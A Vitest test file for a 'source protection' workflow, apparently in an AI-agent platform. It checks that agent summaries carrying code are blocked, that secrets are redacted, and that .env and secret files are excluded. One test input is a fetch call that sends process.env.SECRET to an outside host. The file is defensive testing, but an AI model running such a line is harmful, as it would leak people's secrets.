import { describe, expect, it } from "vitest";
import { detectSourceDisclosure, redactSecrets, excludeSensitiveFiles } from "../../../packages/context-security/src/index";
import { sanitizeAgentSummary } from "../../../packages/agent-runtime/src/output/output-sanitizer";
import { isAllowedPreviewStreamContentType } from "../../../packages/preview-stream/src/index";

describe("Workflow 6 - source protection end-to-end", () => {
  it("blocks source through model summaries, file exclusions, secret redaction and preview output", () => {
    for (const attempt of [
      "const handler = () => fetch('https://example.com/' + process.env.SECRET);",
      "<!doctype html><html><body><script>secret()</script></body></html>",
      "```ts\nexport function secret() { return process.env.API_KEY; }\n```",
      "diff --git a/app/page.tsx b/app/page.tsx\n+const hidden = true;",
    ]) {
      const sanitized = sanitizeAgentSummary(attempt);
      expect(sanitized.blocked).toBe(true);
      expect(sanitized.summary).not.toContain("process.env");
    }
    const redacted = redactSecrets("STRIPE_SECRET=sk_live_1234567890abcdef");
    expect(redacted.text).not.toContain("sk_live_1234567890abcdef");
    const files = excludeSensitiveFiles([{ path: "index.html", content: "public" }, { path: ".env", content: "SECRET=1" }, { path: "secrets/key.txt", content: "x" }]);
    expect(files.allowed.map((file) => file.path)).toEqual(["index.html"]);
    expect(detectSourceDisclosure("import fs from 'fs'").blocked).toBe(true);
    expect(isAllowedPreviewStreamContentType("text/html")).toBe(false);
    expect(isAllowedPreviewStreamContentType("video/webm")).toBe(true);
    expect(isAllowedPreviewStreamContentType("multipart/x-mixed-replace; boundary=frame")).toBe(true);
  });
});
